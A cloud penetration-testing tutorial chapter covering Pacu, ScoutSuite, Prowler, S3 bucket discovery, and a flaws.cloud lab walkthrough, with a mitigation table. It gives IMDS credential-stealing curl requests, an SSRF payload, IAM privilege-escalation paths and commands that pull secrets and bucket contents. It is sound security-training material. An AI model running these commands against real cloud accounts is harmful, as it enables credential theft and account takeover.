# 17.03 — Cloud Security Testing (AWS, Azure, GCP)

Cloud infrastructure has its own attack surface: misconfigured S3 buckets, IMDSv1 SSRF, over-privileged IAM roles, and exposed secrets in repositories.

---

## OSI Layer Context

Cloud attacks are primarily **Layer 7 (Application)** — REST API calls to cloud provider endpoints — with some **Layer 3** considerations for VPC/subnet exposure.

---

## Logical Order

```
1. Discover cloud assets (subdomains, S3 buckets, cloud-hosted services)
2. Test for public S3/blob storage with sensitive data
3. Test for SSRF → IMDS metadata credential theft
4. Enumerate IAM permissions (what can this credential do?)
5. Escalate privileges (IAM privilege escalation)
6. Pivot across cloud services
7. Document findings with blast radius assessment
```

---

## Tools

### Pacu — AWS Exploitation Framework

```bash
# Install
sudo apt install pacu -y
# Or: pip3 install pacu

# Launch
pacu

# Inside Pacu shell:
# Set up keys
set_keys
# Enter: Access Key ID, Secret Access Key, Session Token (if STS)

# Run all enumeration modules
run iam__enum_users_roles_policies_groups
run iam__bruteforce_permissions
run s3__bucket_finder
run ec2__enum
run lambda__enum
run rds__enum
run secretsmanager__enum   # list all secrets (not values, unless perms allow)

# Privilege escalation scanning
run iam__privesc_scan

# Specific module
run s3__download_bucket --bucket-name target-bucket

# Common attack paths:
# 1. iam:CreatePolicyVersion → attach new admin policy version
# 2. iam:AttachUserPolicy → attach existing admin policy
# 3. iam:PassRole + lambda:CreateFunction → pass admin role to Lambda → invoke
# 4. sts:AssumeRole → assume admin role if trust policy misconfigured
```

**OSI Layer:** L7 (AWS API over HTTPS)  
**Weakness exposed:** Over-privileged IAM keys, misconfigured S3, exposed secrets  
**Defense:** Least privilege IAM; SCPs; CloudTrail logging; Access Analyzer

---

### ScoutSuite — Multi-Cloud Auditor

```bash
# Install
pip3 install scoutsuite

# AWS audit
scout aws

# Azure audit
scout azure --cli   # uses az CLI credentials

# GCP audit
scout gcp --user-account

# Output: HTML report in scoutsuite-report/
firefox scoutsuite-report/scoutsuite_results.html

# Check specific services
scout aws --services s3,iam,ec2,rds,lambda

# Custom ruleset
scout aws --ruleset ruleset.json
```

**OSI Layer:** L7  
**Weakness exposed:** Misconfigured S3 ACLs, over-privileged IAM, exposed ports, unencrypted storage  
**Defense:** Regular ScoutSuite scans; AWS Security Hub; Azure Defender

---

### AWS CLI — Manual Enumeration

```bash
# Configure
aws configure
# Enter: Access Key, Secret Key, Region, Output format

# Enumerate identity
aws sts get-caller-identity

# S3 bucket enumeration
aws s3 ls                               # list all buckets
aws s3 ls s3://target-bucket/           # list bucket contents
aws s3 cp s3://target-bucket/secret.txt /tmp/   # download file

# Check public S3 ACL
aws s3api get-bucket-acl --bucket target-bucket
aws s3api get-bucket-policy --bucket target-bucket

# IAM enumeration
aws iam list-users
aws iam list-roles
aws iam list-policies --scope Local
aws iam get-user
aws iam list-attached-user-policies --user-name USERNAME

# EC2 enumeration
aws ec2 describe-instances
aws ec2 describe-security-groups
aws ec2 describe-vpcs

# Secrets Manager
aws secretsmanager list-secrets
aws secretsmanager get-secret-value --secret-id SECRET_ID

# Parameter Store
aws ssm describe-parameters
aws ssm get-parameter --name "/app/db/password" --with-decryption

# Lambda
aws lambda list-functions
aws lambda get-function --function-name TARGET_FUNCTION

# IMDS (Instance Metadata Service) — from compromised EC2
# IMDSv1 (vulnerable — no auth required):
curl http://169.254.169.254/latest/meta-data/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
# → Returns temporary credentials: AccessKeyId, SecretAccessKey, Token

# SSRF → IMDS attack (via web app):
# If web app fetches URLs: submit http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

**OSI Layer:** L7 (HTTPS AWS API), L3 (IMDS link-local 169.254.169.254)  
**Weakness exposed:** Public S3 data, over-permissioned roles, SSRF → credential theft  
**Defense:** Block IMDSv1 (require IMDSv2 with token header); VPC endpoint policies; S3 Block Public Access

---

### S3Scanner / AWSBucketDump — S3 Bucket Discovery

```bash
# S3Scanner
pip3 install s3scanner
s3scanner scan --buckets-file /tmp/bucket_names.txt

# AWSBucketDump
git clone https://github.com/jordanpotti/AWSBucketDump /opt/awsbucketdump
python3 /opt/awsbucketdump/AWSBucketDump.py \
  -D -l bucket_names.txt \
  -g /opt/awsbucketdump/interesting_Keywords.txt

# Manual check
aws s3 ls s3://company-backup --no-sign-request    # anonymous access
aws s3 cp s3://company-backup/database.sql /tmp/ --no-sign-request

# Common bucket naming patterns to try:
# company-backup, company-dev, company-staging, company-prod
# company.com-assets, companyname-uploads, company-logs
```

**OSI Layer:** L7 (HTTPS)  
**Weakness exposed:** Sensitive data in public buckets (backups, PII, source code, credentials)  
**Defense:** S3 Block Public Access (account-level); bucket policies; Macie for sensitive data scanning

---

### Prowler — AWS Security Checks (CIS Benchmark)

```bash
# Install
pip3 install prowler
# Or: git clone https://github.com/prowler-cloud/prowler

# Run all checks
prowler aws

# Specific compliance framework
prowler aws --compliance cis_1.4_aws
prowler aws --compliance pci_3.2.1_aws

# Specific service
prowler aws --service s3
prowler aws --service iam
prowler aws --service ec2

# Output HTML report
prowler aws -M html -o /tmp/prowler_report
```

---

## Hands-On Lab Scenario

**Use FLAWS.CLOUD (legal AWS challenge: flaws.cloud)**

```bash
# Level 1 — Public S3 bucket
# Check if flaws.cloud resolves to S3
dig flaws.cloud
nslookup flaws.cloud
# → Points to s3-website bucket

# Access public bucket
aws s3 ls s3://flaws.cloud --no-sign-request
aws s3 cp s3://flaws.cloud/secret-dd02c7c.html /tmp/ --no-sign-request

# Level 2 — authenticated bucket (need any AWS account)
aws s3 ls s3://level2-c8b217a33fcf1f839f6f1f73a00a9ae7.flaws.cloud

# Level 3 — Credentials in S3
aws s3 ls s3://level3-9afd3927f195e10225021a578e6f78df.flaws.cloud
aws s3 cp s3://level3-9afd3927f195e10225021a578e6f78df.flaws.cloud/.git/ /tmp/ --recursive --no-sign-request
# .git contains credentials committed to history
git log
git show <commit>

# Use credentials for next level...
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| Public S3 bucket | Sensitive data exposure | S3 Block Public Access at account level |
| IMDSv1 accessible | SSRF → credential theft | Require IMDSv2; WAF to block IMDS URLs |
| Over-permissioned IAM | Full cloud account takeover | Least privilege; Access Analyzer; permission boundaries |
| Credentials in git history | Leaked keys used by attackers | git-secrets; trufflehog scan; immediate rotation |
| No CloudTrail | Attacks go unlogged | Enable CloudTrail in all regions |
| Secrets in environment variables | Lambda/ECS credential exposure | AWS Secrets Manager; Parameter Store |
| Default VPC with open security groups | Direct internet access to internal services | Custom VPC; security groups allow minimum only |
